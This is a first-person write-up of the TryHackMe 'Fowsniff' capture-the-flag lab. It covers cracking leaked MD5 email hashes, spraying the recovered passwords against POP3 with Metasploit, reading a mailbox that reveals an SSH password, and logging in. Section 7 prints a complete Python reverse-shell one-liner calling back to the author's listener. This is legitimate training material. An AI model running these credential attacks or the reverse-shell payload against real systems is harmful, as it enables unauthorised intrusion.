# TryHackMe: Fowsniff — Write-up

I started with the scan, followed the company’s breach notice to its leaked email hashes, and used the messages in Seina’s inbox to work out where to try the SSH credentials. After getting in as `baksteen`, I set up a callback shell and confirmed the account at the other end. Here’s how I worked through it.

## 1. I started with a port scan

I began by scanning the target at `10.144.146.235`. Four services stood out: SSH on port 22, the website on port 80, POP3 on port 110, and IMAP on port 143.

```text
PORT    STATE SERVICE VERSION
22/tcp  open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.4
80/tcp  open  http    Apache httpd 2.4.18 ((Ubuntu))
110/tcp open  pop3    Dovecot pop3d
143/tcp open  imap    Dovecot imapd
```

The mail ports gave me a way to investigate the company’s accounts, while SSH could provide a shell if I found a credential that worked there. I checked the website first to understand why the mail services might be useful.

## 2. The website led me to the password leak

The Fowsniff homepage said the site was temporarily out of service. It also said the company had suffered a breach that exposed employee usernames and passwords, and that staff had been instructed to change them. That pointed me toward the leaked credentials.

<img src="images/fowsniff/Screenshot%20From%202026-11-29%2016-40-22.png" alt="Fowsniff website breach notice" width="680">

Following that clue, I opened the leaked password dump. It identified the entries as email-password hashes and specifically called out the exposed POP3 service. I’ve included the dump below because it is the source of the usernames and hashes I used next:

```text
FOWSNIFF CORP PASSWORD LEAK
            ''~``
           ( o o )
+-----.oooO--(_)--Oooo.------+
|                            |
|          FOWSNIFF          |
|            got             |
|           PWN3D!!!         |
|                            |         
|       .oooO                |         
|        (   )   Oooo.       |         
+---------\ (----(   )-------+
           \_)    ) /
                 (_/
FowSniff Corp got pwn3d by B1gN1nj4!
No one is safe from my 1337 skillz!
 
 
mauer@fowsniff:8a28a94a588a95b80163709ab4313aa4
mustikka@fowsniff:ae1644dac5b77c0cf51e0d26ad6d7e56
tegel@fowsniff:1dc352435fecca338acfd4be10984009
baksteen@fowsniff:19f5af754c31f1e2651edde9250d69bb
seina@fowsniff:90dc16d47114aa13671c697fd506cf26
stone@fowsniff:a92b8a29ef1183192e3d35187e0cfabd
mursten@fowsniff:0e9588cb62f4b6f27e33d449e2ba0b3b
parede@fowsniff:4d6e42f56e127803285a0a7649b5ab11
sciana@fowsniff:f7fd98d380735e859f8b2ffbbede5a7e
 
Fowsniff Corporation Passwords LEAKED!
FOWSNIFF CORP PASSWORD DUMP!
 
Here are their email passwords dumped from their databases.
They left their pop3 server WIDE OPEN, too!
 
MD5 is insecure, so you shouldn't have trouble cracking them but I was too lazy haha =P
 
l8r n00bz!
 
B1gN1nj4

-------------------------------------------------------------------------------------------------
This list is entirely fictional and is part of a Capture the Flag educational challenge.

--- THIS IS NOT A REAL PASSWORD LEAK ---
 
All information contained within is invented solely for this purpose and does not correspond
to any real persons or organizations.
 
Any similarities to actual people or entities is purely coincidental and occurred accidentally.

-------------------------------------------------------------------------------------------------
```

I submitted the MD5 values to a hash-cracking service. It returned eight matches; Stone’s hash was the one that did not appear as cracked. The result shown in the screenshot was:

```text
0e9588cb62f4b6f27e33d449e2ba0b3b:carp4ever
19f5af754c31f1e2651edde9250d69bb:skyler22
1dc352435fecca338acfd4be10984009:apples01
4d6e42f56e127803285a0a7649b5ab11:orlando12
8a28a94a588a95b80163709ab4313aa4:mailcall
90dc16d47114aa13671c697fd506cf26:scoobydoo2
ae1644dac5b77c0cf51e0d26ad6d7e56:bilbo101
f7fd98d380735e859f8b2ffbbede5a7e:07011972
```

The screenshot shows these same matches alongside the unrecovered hash.

<img src="images/fowsniff/Screenshot%20From%202026-11-29%2015-40-24.png" alt="Cracking result showing recovered Fowsniff passwords" width="650">

I matched the recovered values back to their accounts before testing them. Keeping that mapping straight mattered because the list included several different employees and the cracked passwords did not line up with the accounts alphabetically.

| Account | Recovered email password |
|---|---|
| `mauer` | `mailcall` |
| `mustikka` | `bilbo101` |
| `tegel` | `apples01` |
| `baksteen` | `skyler22` |
| `seina` | `scoobydoo2` |
| `stone` | Not recovered in my result |
| `mursten` | `carp4ever` |
| `parede` | `orlando12` |
| `sciana` | `07011972` |

## 3. I checked the cracked passwords against POP3

Since the leak specifically called out POP3, I used Metasploit’s POP3 login scanner to test the employee names against the recovered passwords. I prepared one list of usernames and one list of password candidates, then configured the scanner for the target and POP3 port:

```text
❯ msfconsole
msf > search pop3login
[-] No results from search

msf > search pop3_login
Matching Modules
================
0  auxiliary/scanner/pop3/pop3_login  .  normal  No  POP3 Login Utility

msf > use 0
msf auxiliary(scanner/pop3/pop3_login) > set RHOSTS 10.144.146.235
RHOSTS => 10.144.146.235
msf auxiliary(scanner/pop3/pop3_login) > set RPORT 110
RPORT => 110
msf auxiliary(scanner/pop3/pop3_login) > set USER_FILE users.txt
USER_FILE => users.txt
msf auxiliary(scanner/pop3/pop3_login) > set PASS_FILE pass.txt
PASS_FILE => pass.txt
```

I had first searched for `pop3login` without the underscore, so Metasploit returned no module. Searching for `pop3_login` found the right scanner. I then selected it, pointed it at the target on port 110, and supplied my employee and password lists.

My first attempt to start the scanner had an extra quote after `run`. Metasploit rejected it; I removed the quote and ran the module:

```text
msf auxiliary(scanner/pop3/pop3_login) > run'
[-] Parse error: Unmatched quote at 3: ...'

msf auxiliary(scanner/pop3/pop3_login) > run
[-] 10.144.146.235:110 - 10.144.146.235:110 - Failed: 'mauer:carp4ever', '-ERR [AUTH] Authentication failed.'
[-] 10.144.146.235:110 - 10.144.146.235:110 - Failed: 'mauer:skyler22', '-ERR [AUTH] Authentication failed.'
...
[+] 10.144.146.235:110 - 10.144.146.235:110 - Success: 'seina:scoobydoo2' '+OK Logged in.'
...
^C[*] Caught interrupt from the console...
[*] Auxiliary module execution completed
```

The unsuccessful attempts were useful too: the scanner was actually testing the combinations instead of assuming every cracked value worked for every account. It found `seina:scoobydoo2`. The scan continued after that match, so I interrupted it once I had the mailbox credential I needed. This was a confirmed POP3 login; I still had to read the inbox and verify what the emails said.

## 4. I logged in to Seina’s mailbox and read both messages

I also connected to POP3 directly with Netcat so I could inspect the mailbox myself. My first instinct was to type `ls`, but POP3 is a mail protocol rather than a shell, so the server rejected it. I then used POP3’s own commands to log in and list the messages:

```text
❯ nc -v 10.144.146.235 110
Connection to 10.144.146.235 110 port [tcp/pop3] succeeded!
+OK Welcome to the Fowsniff Corporate Mail Server!

ls
-ERR Unknown command.

USER seina
+OK
PASS scoobydoo2
+OK Logged in.
STAT
+OK 2 2902
list
+OK 2 messages:
1 1622
2 1280
.
```

There were two messages. I retrieved them with `RETR 1` and `RETR 2`. The first was an email from A.J. Stone titled **“URGENT! Security EVENT!”**. It confirmed that the company had suffered an email breach and was using a temporary server. The part that changed my next step was Stone’s SSH notice:

```text
Return-Path: <stone@fowsniff>
To: baksteen@fowsniff, mauer@fowsniff, mursten@fowsniff,
    mustikka@fowsniff, parede@fowsniff, sciana@fowsniff, seina@fowsniff,
    tegel@fowsniff
Subject: URGENT! Security EVENT!
From: stone@fowsniff (stone)

Dear All,

A few days ago, a malicious actor was able to gain entry to
our internal email systems. The attacker was able to exploit
incorrectly filtered escape characters within our SQL database
to access our login credentials. Both the SQL and authentication
system used legacy methods that had not been updated in some time.

We have been instructed to perform a complete internal system
overhaul. While the main systems are "in the shop," we have
moved to this isolated, temporary server that has minimal
functionality.

This server is capable of sending and receiving emails, but only
locally. That means you can only send emails to other users, not
to the world wide web. You can, however, access this system via
the SSH protocol.

The temporary password for SSH is "S1ck3nBluff+secureshell"

You MUST change this password as soon as possible, and you will do so under my
guidance. I saw the leak the attacker posted online, and I must say that your
passwords were not very secure.

Come see me in my office at your earliest convenience and we'll set it up.

Thanks,
A.J Stone
```

The second message came from the `baksteen` mailbox and was addressed to Seina as Devin. Skyler joked that she had missed a heated management meeting while sick, and added that A.J. had been telling staff to change their email passwords before it. That explained why Seina might have missed the password discussion, but it did not tell me exactly which password her SSH account would accept.

```text
Return-Path: <baksteen@fowsniff>
To: seina@fowsniff
Subject: You missed out!
From: baksteen@fowsniff

Devin,

You should have seen the brass lay into AJ today!
We are going to be talking about this one for a looooong time hahaha.
Who knew the regional manager had been in the navy? She was swearing like a sailor!

I don't know what kind of pneumonia or something you brought back with
you from your camping trip, but I think I'm coming down with it myself.
How long have you been gone - a week?
Next time you're going to get sick and miss the managerial blowout of the century,
at least keep it to yourself!

I'm going to head home early and eat some chicken soup.
I think I just got an email from Stone, too, but it's probably just some
"Let me explain the tone of my meeting with management" face-saving mail.
I'll read it when I get back.

Feel better,

Skyler

PS: Make sure you change your email password.
AJ had been telling us to do that right before Captain Profanity showed up.
```

After reading both messages, I had two different kinds of credentials to keep track of: Seina’s recovered email password, and the temporary SSH password from Stone’s email. I tested them against SSH rather than assuming that mail access meant shell access.

## 5. I tried SSH as Seina, then changed the account I tested

I first tried Seina’s account. The SSH service accepted a connection, offered password authentication, and rejected the credentials I tried:

```text
❯ ssh seina@10.144.146.235
seina@10.144.146.235's password:
Permission denied, please try again.
seina@10.144.146.235's password:
Permission denied, please try again.
seina@10.144.146.235: Permission denied (publickey,password).
```

I also tried the temporary SSH password from Stone’s email with Seina, but that did not get me in as her. The warning about the server not using a post-quantum key exchange appeared during the connection; it was informational and not the reason authentication failed.

After those failures, I checked the same mailbox over IMAP as a second way to confirm what was there. The IMAP service also accepted Seina’s email credential, showed one INBOX with two messages, and returned the same subjects. I used these commands:

```text
❯ nc 10.144.146.235 143
* OK [CAPABILITY IMAP4rev1 ... AUTH=PLAIN] Welcome to the Fowsniff Corporate Mail Server!
a LOGIN seina scoobydoo2
a OK [... ] Logged in
b LIST "" "*"
* LIST (\HasNoChildren) "/" INBOX
b OK List completed
c SELECT INBOX
* 2 EXISTS
c OK [READ-WRITE] Select completed
d FETCH 1:* (UID FLAGS ENVELOPE)
* 1 FETCH ... "URGENT! Security EVENT!" ...
* 2 FETCH ... "You missed out!" ...
d OK Fetch completed
```

IMAP confirmed I had read the only two messages in the inbox. I then tried `Devin` as an SSH username because that was the name in the email, but that was rejected too. At that point, I stopped guessing names and tried the actual account that had sent the message: `baksteen`.


```text
❯ ssh baksteen@10.144.146.235
baksteen@10.144.146.235's password:

   ****  Welcome to the Fowsniff Corporate Server! ****

              ---------- NOTICE: ----------

 * Due to the recent security breach, we are running on a very minimal system.
 * Contact AJ Stone -IMMEDIATELY- about changing your email and SSH passwords.
```

I used Stone’s temporary SSH password with the `baksteen` account. That login succeeded and gave me a shell as `baksteen`; the same password had not worked with Seina’s account.

## 6. I checked Python and worked through my first callback attempts

After SSH accepted me as `baksteen`, I started preparing a reverse shell from the Maildir. I checked which Python version was installed:

```text
baksteen@fowsniff:~/Maildir$ which python
baksteen@fowsniff:~/Maildir$ which python3
/usr/bin/python3
```

Only `python3` returned a path. I had saved shell commands such as `export RHOST=...` into a file and then tried to run that file with Python. That was the wrong format, and Python reported a syntax error:

```text
baksteen@fowsniff:~/Maildir$ python3 rev.py
  File "rev.py", line 2
    rt RHOST="192.168.192.10";export RPORT=8001;python3 -c ...
           ^
SyntaxError: invalid syntax
```

I also tried to connect before a listener was ready. That attempt failed with:

```text
Traceback (most recent call last):
  File "<string>", line 1, in <module>
ConnectionRefusedError: [Errno 111] Connection refused
```

After those errors, I checked the account and continued looking through the directories I had access to:

```text
baksteen@fowsniff:~/Maildir$ id
uid=1004(baksteen) gid=100(users) groups=100(users),1001(baksteen)

baksteen@fowsniff:~/Maildir/cur$ ls -la
total 16
drwx------ 2 baksteen users 4096 Nov 29 08:31 .
drwx------ 5 baksteen users 4096 Nov 29 08:26 ..
-rw-r--r-- 1 baksteen users  426 Nov 29 08:30 rev.py
-rw-r--r-- 1 baksteen users  224 Nov 29 08:31 revv.py
```

I had made another file with the same shell-versus-Python mistake. Running it produced another syntax error. I then moved back through the Maildir and home directory, checked the available folders, and confirmed again that I was operating as `baksteen`.

## 7. I caught the reverse shell on my machine

I configured the reverse-shell generator for my callback address, `192.168.192.10`, and port `8001`. It displayed a Python 3 payload that connects to my listener and attaches a shell to the connection:

```text
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.192.10",8001));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/sh")'
```

<img src="images/fowsniff/Screenshot%20From%202026-11-29%2016-40-27.png" alt="Python reverse-shell generator set to 192.168.192.10 port 8001" width="620">

I exited the SSH session, returned to my local terminal, and started a Netcat listener on port 8001. The target connected back, and I checked the identity from the new shell:

```text
❯ nc -lvnp 8001
Listening on 0.0.0.0 8001
Connection received on 10.144.146.235 46800
$ id
uid=1004(baksteen) gid=100(users) groups=100(users),1001(baksteen)
$ whoami
baksteen
```

That confirmed the reverse shell was working and returned me to a prompt as `baksteen`. This was the final access step in my Fowsniff run.

## Conclusion

The chain came together from the breach notice: I recovered eight weak email passwords from the leaked MD5 hashes, used Seina’s credentials to read the mailbox, followed Stone’s SSH clue, and connected as `baksteen`. I finished by receiving a callback shell and confirming `whoami` returned `baksteen`.
